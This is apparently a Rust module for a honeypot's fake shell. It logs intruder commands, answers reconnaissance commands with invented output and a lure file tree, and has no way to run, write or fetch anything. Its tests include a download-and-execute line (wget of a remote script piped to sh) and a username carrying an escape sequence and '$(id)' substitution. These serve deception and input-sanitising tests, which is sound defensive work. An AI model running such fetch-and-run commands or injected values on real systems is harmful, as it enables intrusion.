//! The fake shell. It logs each command and answers the ones an intruder
//! types first from a script. It has no way to run, write or fetch.

use super::{Host, Io, Look};
use crate::event::What;

pub enum Turn {
    Prompt,
    Exit,
}

pub struct Session {
    user: String,
    host: String,
    look: Look,
    cwd: String,
}

/// Folders and what is in them. A name ending in `/` is a folder.
const TREE: &[(&str, &[&str])] = &[
    (
        "/",
        &[
            "bin/", "dev/", "etc/", "home/", "proc/", "root/", "srv/", "tmp/", "usr/", "var/",
        ],
    ),
    ("/srv", &["backups/", "customers/", "payroll/"]),
    (
        "/srv/backups",
        &["db-full.sql.gz", "nas-config.tar", "router.cfg"],
    ),
    ("/srv/customers", &["contacts.csv", "contracts/"]),
    ("/srv/customers/contracts", &["2025.zip", "2026.zip"]),
    ("/srv/payroll", &["bank-details.xlsx", "salaries-2026.xlsx"]),
    ("/root", &["notes.txt"]),
    ("/home", &["admin/", "backup/"]),
    ("/home/admin", &["notes.txt"]),
    ("/home/backup", &[]),
    ("/etc", &["hostname", "hosts", "passwd", "shadow", "ssh/"]),
    ("/etc/ssh", &["sshd_config"]),
    ("/tmp", &[]),
    ("/var", &["log/", "www/"]),
    ("/var/log", &[]),
    ("/var/www", &["index.html"]),
    ("/bin", &["busybox", "sh"]),
    ("/usr", &["bin/", "lib/"]),
    ("/dev", &["null", "zero"]),
    ("/proc", &["cpuinfo", "meminfo", "mounts", "version"]),
];

/// Commands one line may chain. A longer line is logged and cut.
const CHAIN_MAX: usize = 16;

impl Session {
    pub fn new(user: &str, host: &Host) -> Session {
        let user: String = user
            .chars()
            .filter(|c| c.is_ascii_alphanumeric() || "-_.".contains(*c))
            .take(32)
            .collect();
        let user = if user.is_empty() {
            "admin".into()
        } else {
            user
        };
        let cwd = if user == "root" {
            "/root"
        } else {
            "/home/admin"
        };
        Session {
            user,
            host: host.name.clone(),
            look: host.look,
            cwd: cwd.into(),
        }
    }

    pub fn welcome(&self) -> String {
        match self.look {
            Look::Camera => "\r\nBusyBox v1.22.1 built-in shell (ash)\r\n\r\n".into(),
            _ => format!(
                "Linux {} {} #1 SMP {}\r\nLast login: Mon Dec 14 09:12:44 on tty1\r\n",
                self.host,
                self.kernel(),
                self.machine()
            ),
        }
    }

    pub fn prompt(&self) -> String {
        let root = if self.user == "root" { '#' } else { '$' };
        match self.look {
            Look::Camera => format!("{root} "),
            _ => format!("{}@{}:{}{root} ", self.user, self.host, self.shown_cwd()),
        }
    }

    fn home(&self) -> &str {
        if self.user == "root" {
            "/root"
        } else {
            "/home/admin"
        }
    }

    fn shown_cwd(&self) -> String {
        match self.cwd.strip_prefix(self.home()) {
            Some(rest) => format!("~{rest}"),
            None => self.cwd.clone(),
        }
    }

    fn kernel(&self) -> &'static str {
        match self.look {
            Look::Camera => "3.10.14",
            _ => "6.1.0-28-amd64",
        }
    }

    fn machine(&self) -> &'static str {
        match self.look {
            Look::Camera => "mips",
            _ => "x86_64",
        }
    }

    /// Logs `line` and answers it, with CR LF at each line's end.
    pub fn run(&mut self, line: &str, io: &mut Io) -> Turn {
        let line = line.trim();
        if line.is_empty() {
            return Turn::Prompt;
        }
        io.saw(What::Command { line: line.into() });
        for part in line
            .split([';', '\n'])
            .flat_map(|p| p.split("&&"))
            .flat_map(|p| p.split("||"))
            .take(CHAIN_MAX)
        {
            // A pipe shows its first command's answer: close enough, and
            // what they typed is in the log whole.
            let first = part.split('|').next().unwrap_or_default();
            let words: Vec<&str> = first.split_whitespace().collect();
            let quiet = first.contains('>');
            match self.one(&words) {
                None => return Turn::Exit,
                Some(out) if quiet && !out.contains("not found") => {}
                Some(out) => io.say(out.replace('\n', "\r\n")),
            }
        }
        Turn::Prompt
    }

    /// One command's answer, or None to log out.
    fn one(&mut self, words: &[&str]) -> Option<String> {
        let words = match words {
            [
                "sudo" | "busybox" | "/bin/busybox" | "nohup" | "exec",
                rest @ ..,
            ] if !rest.is_empty() => rest,
            w => w,
        };
        let Some((&cmd, args)) = words.split_first() else {
            return Some(String::new());
        };
        let name = cmd.rsplit('/').next().unwrap_or(cmd);
        let path = args.iter().find(|a| !a.starts_with('-')).copied();
        Some(match name {
            "exit" | "logout" | "quit" => return None,
            "uname" => match args.first() {
                Some(a) if a.contains('a') => format!(
                    "Linux {} {} #1 SMP {} GNU/Linux\n",
                    self.host,
                    self.kernel(),
                    self.machine()
                ),
                Some(&"-m") => format!("{}\n", self.machine()),
                Some(&"-r") => format!("{}\n", self.kernel()),
                Some(&"-n") => format!("{}\n", self.host),
                _ => "Linux\n".into(),
            },
            "id" if self.user == "root" => "uid=0(root) gid=0(root) groups=0(root)\n".into(),
            "id" => format!("uid=1000({0}) gid=1000({0}) groups=1000({0}),27(sudo)\n", self.user),
            "whoami" => format!("{}\n", self.user),
            "hostname" => format!("{}\n", self.host),
            "pwd" => format!("{}\n", self.cwd),
            "cd" => self.cd(path),
            "ls" | "dir" | "ll" => {
                let long = name == "ll" || args.iter().any(|a| a.starts_with('-') && a.contains('l'));
                self.ls(path, long)
            }
            "cat" | "more" | "less" | "head" | "tail" => match path {
                Some(p) => self.cat(p),
                None => String::new(),
            },
            "echo" => format!("{}\n", args.join(" ").replace(['"', '\''], "")),
            "ps" => "  PID TTY          TIME CMD\n    1 ?        00:00:03 init\n  412 ?        00:00:00 sshd\n  530 ?        00:01:12 smbd\n  877 pts/0    00:00:00 sh\n".into(),
            "w" | "who" => format!("{} pts/0        2026-12-14 09:12\n", self.user),
            "uptime" => " 09:14:02 up 41 days,  3:22,  1 user,  load average: 0.08, 0.03, 0.01\n".into(),
            "free" => "               total        used        free\nMem:         8039104     1204480     5120332\nSwap:        2097148           0     2097148\n".into(),
            "df" => "Filesystem     1K-blocks      Used Available Use% Mounted on\n/dev/sda1       61255492  11204212  46907244  20% /\n/dev/sdb1     3844640232 2910022104 739256432  80% /srv\n".into(),
            "nproc" => "4\n".into(),
            "history" => "    1  cd /srv/backups\n    2  ls -l\n    3  mysql -u root -p\n".into(),
            // They try, and the network never answers.
            "wget" | "curl" | "tftp" | "ftpget" => {
                format!("{name}: can't connect to remote host: Connection timed out\n")
            }
            "chmod" | "chown" | "rm" | "mkdir" | "touch" | "mv" | "cp" | "export" | "unset"
            | "kill" | "killall" | "pkill" | "iptables" | "ulimit" | "set" | "sleep" | "true"
            | "sync" | "sh" | "bash" | "ash" | "enable" | "system" | "shell" | "crontab"
            | "passwd" | "history-c" => String::new(),
            "ip" | "ifconfig" => "eth0: <BROADCAST,MULTICAST,UP> mtu 1500 state UP\n".into(),
            "netstat" | "ss" => "Proto Recv-Q Send-Q Local Address           State\ntcp        0      0 0.0.0.0:22              LISTEN\ntcp        0      0 0.0.0.0:445             LISTEN\n".into(),
            _ => format!("sh: {}: not found\n", cmd.chars().take(64).collect::<String>()),
        })
    }

    /// `path` from here, with `.` and `..` worked out.
    fn full(&self, path: &str) -> String {
        let path = path.trim_matches(['"', '\'']);
        let start = match path.strip_prefix('~') {
            Some(rest) => format!("{}{rest}", self.home()),
            None if path.starts_with('/') => path.into(),
            None => format!("{}/{path}", self.cwd),
        };
        let mut parts: Vec<&str> = Vec::new();
        for p in start.split('/') {
            match p {
                "" | "." => {}
                ".." => {
                    parts.pop();
                }
                p if parts.len() < 32 => parts.push(p),
                _ => {}
            }
        }
        format!("/{}", parts.join("/"))
    }

    fn cd(&mut self, path: Option<&str>) -> String {
        let to = self.full(path.unwrap_or("~"));
        if TREE.iter().any(|(p, _)| *p == to) {
            self.cwd = to;
            String::new()
        } else {
            format!("sh: cd: can't cd to {}\n", path.unwrap_or("~"))
        }
    }

    fn ls(&self, path: Option<&str>, long: bool) -> String {
        let at = path.map_or_else(|| self.cwd.clone(), |p| self.full(p));
        let Some((_, names)) = TREE.iter().find(|(p, _)| *p == at) else {
            return format!("ls: {}: No such file or directory\n", path.unwrap_or("."));
        };
        let mut out = String::new();
        for n in *names {
            let plain = n.trim_end_matches('/');
            if long {
                let (mode, size) = if n.ends_with('/') {
                    ("drwxr-x---  2", 4096)
                } else {
                    // The same size for the same name on every look.
                    let sum: usize = n.bytes().map(usize::from).sum();
                    ("-rw-r-----  1", sum * 37)
                };
                out.push_str(&format!(
                    "{mode} root root {size:>8} Dec 14 09:12 {plain}\n"
                ));
            } else {
                out.push_str(plain);
                out.push_str("  ");
            }
        }
        if !long && !out.is_empty() {
            out.truncate(out.trim_end().len());
            out.push('\n');
        }
        out
    }

    fn cat(&self, path: &str) -> String {
        match self.full(path).as_str() {
            "/etc/passwd" => "root:x:0:0:root:/root:/bin/sh\nadmin:x:1000:1000::/home/admin:/bin/sh\nbackup:x:1001:1001::/home/backup:/bin/sh\n".into(),
            "/etc/hostname" => format!("{}\n", self.host),
            "/etc/hosts" => format!("127.0.0.1 localhost\n127.0.1.1 {}\n", self.host),
            "/proc/version" => format!("Linux version {} (gcc) #1 SMP\n", self.kernel()),
            "/proc/cpuinfo" if self.look == Look::Camera => {
                "system type\t\t: MT7628\nprocessor\t\t: 0\ncpu model\t\t: MIPS 24KEc V5.5\n".into()
            }
            "/proc/cpuinfo" => "processor\t: 0\nvendor_id\t: GenuineIntel\nmodel name\t: Intel(R) Celeron(R) J4125 CPU @ 2.00GHz\ncpu cores\t: 4\n".into(),
            "/proc/meminfo" => "MemTotal:        8039104 kB\nMemFree:         5120332 kB\n".into(),
            "/proc/mounts" => "/dev/sda1 / ext4 rw 0 0\n/dev/sdb1 /srv ext4 rw 0 0\n".into(),
            "/root/notes.txt" | "/home/admin/notes.txt" => {
                "backups run nightly to /srv/backups\npayroll share moved to /srv/payroll\n".into()
            }
            p => {
                let (dir, name) = p.rsplit_once('/').unwrap_or(("", p));
                let dir = if dir.is_empty() { "/" } else { dir };
                let there = TREE
                    .iter()
                    .any(|(d, names)| *d == dir && names.contains(&name));
                if there {
                    format!("cat: {path}: Permission denied\n")
                } else {
                    format!("cat: {path}: No such file or directory\n")
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ask(line: &str) -> (String, Vec<What>) {
        let host = Host {
            name: "NAS-BACKUP".into(),
            look: Look::Nas,
        };
        let mut tries = 0;
        let mut io = Io::new(&host, &mut tries);
        let mut s = Session::new("root", &host);
        s.run(line, &mut io);
        (String::from_utf8(io.out).unwrap(), io.seen)
    }

    #[test]
    fn answers_what_intruders_type_first() {
        assert!(ask("id").0.starts_with("uid=0(root)"));
        assert!(ask("cd /srv; ls").0.contains("payroll"));
        assert!(
            ask("cat /etc/passwd | grep root")
                .0
                .contains("admin:x:1000")
        );
        assert!(
            ask("cat /srv/payroll/bank-details.xlsx")
                .0
                .contains("Permission denied")
        );
        assert!(ask("nmap 10.0.0.0/24").0.contains("nmap: not found"));
        assert!(ask("ls -l ../srv/backups").0.contains("router.cfg\r\n"));
    }

    #[test]
    fn the_log_keeps_the_whole_line() {
        let line = "cd /tmp && wget http://203.0.113.5/x.sh; sh x.sh";
        let (out, seen) = ask(line);
        assert!(out.contains("timed out"));
        assert_eq!(seen, [What::Command { line: line.into() }]);
    }

    #[test]
    fn a_long_chain_and_a_deep_path_are_cut() {
        assert!(ask(&"id;".repeat(5000)).0.len() < 2000);
        assert!(ask(&format!("cd {}", "a/".repeat(5000))).0.len() < 12_000);
        assert_eq!(ask("cd ../../../..; pwd").0, "/\r\n");
    }

    #[test]
    fn a_strange_name_never_reaches_the_prompt() {
        let host = Host {
            name: "X".into(),
            look: Look::Server,
        };
        let s = Session::new("a\x1b[2J$(id)", &host);
        assert_eq!(s.prompt(), "a2Jid@X:~$ ");
    }
}
